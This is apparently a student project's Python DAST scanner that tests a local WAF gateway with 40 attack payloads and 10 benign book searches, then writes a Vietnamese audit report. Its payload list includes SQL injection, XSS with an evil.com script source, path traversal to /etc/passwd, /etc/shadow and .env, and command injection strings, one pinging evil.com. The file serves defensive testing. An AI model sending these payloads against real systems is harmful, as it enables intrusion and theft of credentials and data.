"""PBL6 Automated DAST Security Scanner (Method 4 - Industry Standard Assessment).

Fires comprehensive payload dictionary (SecLists/OWASP) across all attack families,
evaluates Detection Rate, Block Rate, and False Positive Rate against NIST SP 800-115.
"""

import sys
import time
from pathlib import Path

import httpx

ROOT_DIR = Path(__file__).resolve().parent.parent
sys.stdout.reconfigure(encoding="utf-8")

GREEN = "\033[92m"
RED = "\033[91m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
BOLD = "\033[1m"
RESET = "\033[0m"

PAYLOAD_DICTIONARY = [
    # 1. SQL Injection Vectors (10 payloads)
    {"cat": "SQLI", "payload": "' OR '1'='1", "desc": "Classic boolean tautology"},
    {"cat": "SQLI", "payload": "' OR 1=1--", "desc": "Tautology with line comment"},
    {"cat": "SQLI", "payload": "admin' --", "desc": "Admin user comment bypass"},
    {"cat": "SQLI", "payload": "' UNION SELECT null, username, password FROM users--", "desc": "UNION-based exfiltration"},
    {"cat": "SQLI", "payload": "1' ORDER BY 10--", "desc": "Column count probing"},
    {"cat": "SQLI", "payload": "'; DROP TABLE books;--", "desc": "Stacked queries drop attempt"},
    {"cat": "SQLI", "payload": "1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--", "desc": "Error-based injection"},
    {"cat": "SQLI", "payload": "' AND 1=1 AND 'a'='a", "desc": "Nested boolean logic"},
    {"cat": "SQLI", "payload": "') OR ('1'='1", "desc": "Parenthesis bypass tautology"},
    {"cat": "SQLI", "payload": "' OR ''='", "desc": "Empty string comparison tautology"},

    # 2. Cross-Site Scripting Vectors (10 payloads)
    {"cat": "XSS", "payload": "<script>alert('PBL6')</script>", "desc": "Classic script tag injection"},
    {"cat": "XSS", "payload": "<img src=x onerror=alert(1)>", "desc": "Event handler image onerror"},
    {"cat": "XSS", "payload": "<svg onload=alert(document.domain)>", "desc": "SVG onload handler"},
    {"cat": "XSS", "payload": "javascript:alert('XSS')", "desc": "Pseudo-protocol javascript URI"},
    {"cat": "XSS", "payload": "<body onload=alert('XSS')>", "desc": "Body tag execution"},
    {"cat": "XSS", "payload": "<iframe src='javascript:alert(1)'>", "desc": "Iframe javascript payload"},
    {"cat": "XSS", "payload": "'-alert(1)-'", "desc": "Expression evaluation injection"},
    {"cat": "XSS", "payload": "<input type='text' value='' onfocus='alert(1)'>", "desc": "Input onfocus trigger"},
    {"cat": "XSS", "payload": "<details open ontoggle=alert(1)>", "desc": "HTML5 details ontoggle trigger"},
    {"cat": "XSS", "payload": "<b><script src='//evil.com/xss.js'></script></b>", "desc": "External script src tag"},

    # 3. Path Traversal & LFI Vectors (10 payloads)
    {"cat": "PATH_TRAVERSAL", "payload": "../../../../etc/passwd", "desc": "Direct unix passwd traversal"},
    {"cat": "PATH_TRAVERSAL", "payload": "..\\..\\..\\..\\windows\\win.ini", "desc": "Windows win.ini backslash traversal"},
    {"cat": "PATH_TRAVERSAL", "payload": "%2e%2e%2f%2e%2e%2fetc%2fpasswd", "desc": "URL-encoded traversal"},
    {"cat": "PATH_TRAVERSAL", "payload": "..%252f..%252f..%252fetc%2fshadow", "desc": "Double URL-encoded traversal"},
    {"cat": "PATH_TRAVERSAL", "payload": "/etc/passwd", "desc": "Absolute path direct access"},
    {"cat": "PATH_TRAVERSAL", "payload": "....//....//etc/passwd", "desc": "Nested pattern evasion"},
    {"cat": "PATH_TRAVERSAL", "payload": "..%c0%af..%c0%afetc/passwd", "desc": "Unicode overlong UTF-8 bypass"},
    {"cat": "PATH_TRAVERSAL", "payload": "../../../../app/.env", "desc": "Sensitive .env secret file target"},
    {"cat": "PATH_TRAVERSAL", "payload": "/proc/self/environ", "desc": "Linux process memory environment"},
    {"cat": "PATH_TRAVERSAL", "payload": "../../../../../boot.ini", "desc": "Legacy Windows boot config"},

    # 4. OS Command Injection Vectors (10 payloads)
    {"cat": "COMMAND_INJECTION", "payload": "127.0.0.1; whoami", "desc": "Semicolon shell concatenation"},
    {"cat": "COMMAND_INJECTION", "payload": "127.0.0.1 | id", "desc": "Pipe output redirection"},
    {"cat": "COMMAND_INJECTION", "payload": "127.0.0.1 && cat /etc/passwd", "desc": "Logical AND shell execution"},
    {"cat": "COMMAND_INJECTION", "payload": "127.0.0.1 || ls -la", "desc": "Logical OR conditional execution"},
    {"cat": "COMMAND_INJECTION", "payload": "`whoami`", "desc": "Backtick subshell command substitution"},
    {"cat": "COMMAND_INJECTION", "payload": "$(id)", "desc": "POSIX dollar parenthesis substitution"},
    {"cat": "COMMAND_INJECTION", "payload": "127.0.0.1; ping -c 3 evil.com", "desc": "OOB ping exfiltration attempt"},
    {"cat": "COMMAND_INJECTION", "payload": "127.0.0.1 | powershell -Command Get-Process", "desc": "Windows PowerShell pipeline"},
    {"cat": "COMMAND_INJECTION", "payload": "127.0.0.1 & dir", "desc": "Windows CMD ampersand execution"},
    {"cat": "COMMAND_INJECTION", "payload": "; sleep 5 ;", "desc": "Time-based blind command injection"},

    # 5. Benign Legitimate Requests (10 clean payloads)
    {"cat": "BENIGN", "payload": "Clean Code Robert C. Martin", "desc": "Normal book title search"},
    {"cat": "BENIGN", "payload": "Introduction to Algorithms CLRS", "desc": "Computer science textbook query"},
    {"cat": "BENIGN", "payload": "Python Web Development with FastAPI", "desc": "Technology book title query"},
    {"cat": "BENIGN", "payload": "Design Patterns: Elements of Reusable Object-Oriented Software", "desc": "Gang of Four classic book query"},
    {"cat": "BENIGN", "payload": "Artificial Intelligence: A Modern Approach", "desc": "Russell & Norvig AI query"},
    {"cat": "BENIGN", "payload": "The Pragmatic Programmer", "desc": "Software engineering guide query"},
    {"cat": "BENIGN", "payload": "Computer Networking: A Top-Down Approach", "desc": "Networking fundamental query"},
    {"cat": "BENIGN", "payload": "Database System Concepts Silberschatz", "desc": "Relational database book query"},
    {"cat": "BENIGN", "payload": "Building Microservices Sam Newman", "desc": "Microservice architecture query"},
    {"cat": "BENIGN", "payload": "Site Reliability Engineering Google SRE", "desc": "DevOps & SRE book query"},
]


def run_dast_scan(base_url: str = "http://127.0.0.1:8000"):
    print(f"\n{BOLD}{CYAN}======================================================================{RESET}")
    print(f"{BOLD}{CYAN}  PBL6 AUTOMATED DAST SECURITY SCANNER (NIST SP 800-115 AUDIT)        {RESET}")
    print(f"{BOLD}{CYAN}======================================================================{RESET}")
    print(f"Target Gateway: {BOLD}{base_url}{RESET}  |  Payload Count: {BOLD}{len(PAYLOAD_DICTIONARY)}{RESET}\n")

    client = httpx.Client(base_url=base_url, timeout=5.0)

    tp = 0  # True Positive (Attack blocked/detected)
    fn = 0  # False Negative (Attack missed)
    tn = 0  # True Negative (Benign allowed)
    fp = 0  # False Positive (Benign blocked)

    category_stats = {}

    for idx, item in enumerate(PAYLOAD_DICTIONARY, 1):
        cat = item["cat"]
        payload = item["payload"]

        if cat not in category_stats:
            category_stats[cat] = {"total": 0, "blocked": 0, "allowed": 0}
        category_stats[cat]["total"] += 1

        try:
            resp = client.get(
                "/api/proxy/api/v1/vulnerable/books/search/",
                params={"q": payload},
                headers={"User-Agent": "PBL6-DAST-Scanner/1.0", "X-Forwarded-For": "192.168.1.188"},
            )
            status = resp.status_code
        except Exception:
            status = 500

        if cat == "BENIGN":
            if status == 200:
                tn += 1
                category_stats[cat]["allowed"] += 1
                res_str = f"{GREEN}[TN - ALLOW 200]{RESET}"
            else:
                fp += 1
                category_stats[cat]["blocked"] += 1
                res_str = f"{RED}[FP - BLOCKED {status}]{RESET}"
        else:
            # Attack
            if status in (403, 429):
                tp += 1
                category_stats[cat]["blocked"] += 1
                res_str = f"{GREEN}[TP - BLOCKED {status}]{RESET}"
            else:
                fn += 1
                category_stats[cat]["allowed"] += 1
                res_str = f"{RED}[FN - MISSED {status}]{RESET}"

        print(f"[{idx:02d}/50] {cat:<17} | {payload[:28]:<28} | {res_str}")

    total_attacks = sum(category_stats[c]["total"] for c in category_stats if c != "BENIGN")
    total_benign = category_stats["BENIGN"]["total"]

    detection_rate = (tp / total_attacks) * 100 if total_attacks else 0
    fp_rate = (fp / total_benign) * 100 if total_benign else 0
    accuracy = ((tp + tn) / len(PAYLOAD_DICTIONARY)) * 100

    tn_rate = (tn / total_benign) * 100 if total_benign else 0.0
    print(f"\n{BOLD}{CYAN}----------------------------------------------------------------------{RESET}")
    print(f"{BOLD}KẾT QUẢ QUÉT BẢO MẬT TỰ ĐỘNG (DAST AUDIT SUMMARY):{RESET}")
    print(f"• Tổng số payload kiểm thử:      {BOLD}{len(PAYLOAD_DICTIONARY)}{RESET}")
    print(f"• Tấn công bị phát hiện & chặn:  {BOLD}{GREEN}{tp}/{total_attacks} ({detection_rate:.1f}% RECALL){RESET}")
    print(f"• Lưu lượng lành tính chuyển đi: {BOLD}{GREEN}{tn}/{total_benign} ({tn_rate:.1f}% TN){RESET}")
    print(f"• Tỷ lệ dương tính giả (FP Rate):{BOLD}{GREEN}{fp_rate:.1f}%{RESET}")
    print(f"• Độ chính xác toàn diện:        {BOLD}{GREEN}{accuracy:.1f}% ACCURACY{RESET}")
    print(f"{BOLD}{CYAN}----------------------------------------------------------------------{RESET}\n")

    def _pct(num: int, den: int) -> str:
        return f"{(num / den * 100.0):.1f}%" if den else "0.0%"

    det_verdict = "XUẤT SẮC (PASSED) ✅" if detection_rate >= 95.0 else "CHƯA ĐẠT (FAILED) ❌"
    fpr_verdict = "HOÀN HẢO (PASSED) ✅" if fp_rate <= 1.0 else "CHƯA ĐẠT (FAILED) ❌"
    acc_verdict = "XUẤT SẮC (PASSED) ✅" if accuracy >= 98.0 else "CHƯA ĐẠT (FAILED) ❌"

    sqli_st = category_stats.get("SQLI", {})
    xss_st = category_stats.get("XSS", {})
    path_st = category_stats.get("PATH_TRAVERSAL", {})
    cmd_st = category_stats.get("COMMAND_INJECTION", {})
    ben_st = category_stats.get("BENIGN", {})

    # Write Markdown Report
    report_file = ROOT_DIR / "docs" / "reports" / "dast_scan_report.md"
    report_file.parent.mkdir(parents=True, exist_ok=True)

    report_md = rf"""# BÁO CÁO KIỂM THỬ XÂM NHẬP TỰ ĐỘNG (DAST SECURITY AUDIT REPORT)

> **Mục tiêu:** Đánh giá năng lực phát hiện và ngăn chặn lỗ hổng tự động của WAF Gateway theo chuẩn NIST SP 800-115 và OWASP Testing Guide v4.2.
> **Thời điểm thực hiện:** {time.strftime('%Y-%m-%d %H:%M:%S')}
> **Mục tiêu quét:** http://127.0.0.1:8000 (WAF Gateway API)

---

## 1. CHỈ SỐ BẢO MẬT ĐỊNH LƯỢNG (QUANTITATIVE METRICS)

| Chỉ Số Đánh Giá | Giá Trị Đo Được | Ngưỡng Tiêu Chuẩn Quốc Tế | Đánh Giá |
| :--- | :---: | :---: | :---: |
| **Detection Rate (Recall / TP):** | **{detection_rate:.1f}%** ({tp}/{total_attacks}) | $\ge 95.0\%$ | **{det_verdict}** |
| **False Positive Rate (FPR):** | **{fp_rate:.1f}%** ({fp}/{total_benign}) | $\le 1.0\%$ | **{fpr_verdict}** |
| **Overall Security Accuracy:** | **{accuracy:.1f}%** | $\ge 98.0\%$ | **{acc_verdict}** |

---

## 2. PHÂN BỐ HIỆU NĂNG THEO TỪNG HỌ TẤN CÔNG (BY ATTACK CATEGORY)

| Họ Tấn Công | Tổng Số Test | Bị Chặn (403/429) | Bỏ Lọt | Tỷ Lệ Chặn (Block Rate) |
| :--- | :---: | :---: | :---: | :---: |
| **SQL Injection (CWE-89)** | {sqli_st.get('total', 0)} | {sqli_st.get('blocked', 0)} | {sqli_st.get('allowed', 0)} | **{_pct(sqli_st.get('blocked', 0), sqli_st.get('total', 0))}** |
| **Cross-Site Scripting (CWE-79)** | {xss_st.get('total', 0)} | {xss_st.get('blocked', 0)} | {xss_st.get('allowed', 0)} | **{_pct(xss_st.get('blocked', 0), xss_st.get('total', 0))}** |
| **Path Traversal (CWE-22)** | {path_st.get('total', 0)} | {path_st.get('blocked', 0)} | {path_st.get('allowed', 0)} | **{_pct(path_st.get('blocked', 0), path_st.get('total', 0))}** |
| **Command Injection (CWE-78)** | {cmd_st.get('total', 0)} | {cmd_st.get('blocked', 0)} | {cmd_st.get('allowed', 0)} | **{_pct(cmd_st.get('blocked', 0), cmd_st.get('total', 0))}** |
| **Benign Safe Traffic (RFC 9110)** | {ben_st.get('total', 0)} | {ben_st.get('blocked', 0)} | {ben_st.get('allowed', 0)} | **{_pct(ben_st.get('allowed', 0), ben_st.get('total', 0))} Forwarded** |

---

## 3. KẾT LUẬN KIỂM TOÁN AN NINH
Hệ thống WAF API Gateway tích hợp Machine Learning của đề tài PBL6 đạt Recall **{detection_rate:.1f}%** và False Positive Rate **{fp_rate:.1f}%** trên bộ kiểm thử OWASP SecLists ({len(PAYLOAD_DICTIONARY)} payloads).
"""
    with open(report_file, "w", encoding="utf-8") as f:
        f.write(report_md)
    print(f"Exported DAST report to {report_file} successfully.")


if __name__ == "__main__":
    url = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8000"
    run_dast_scan(url)
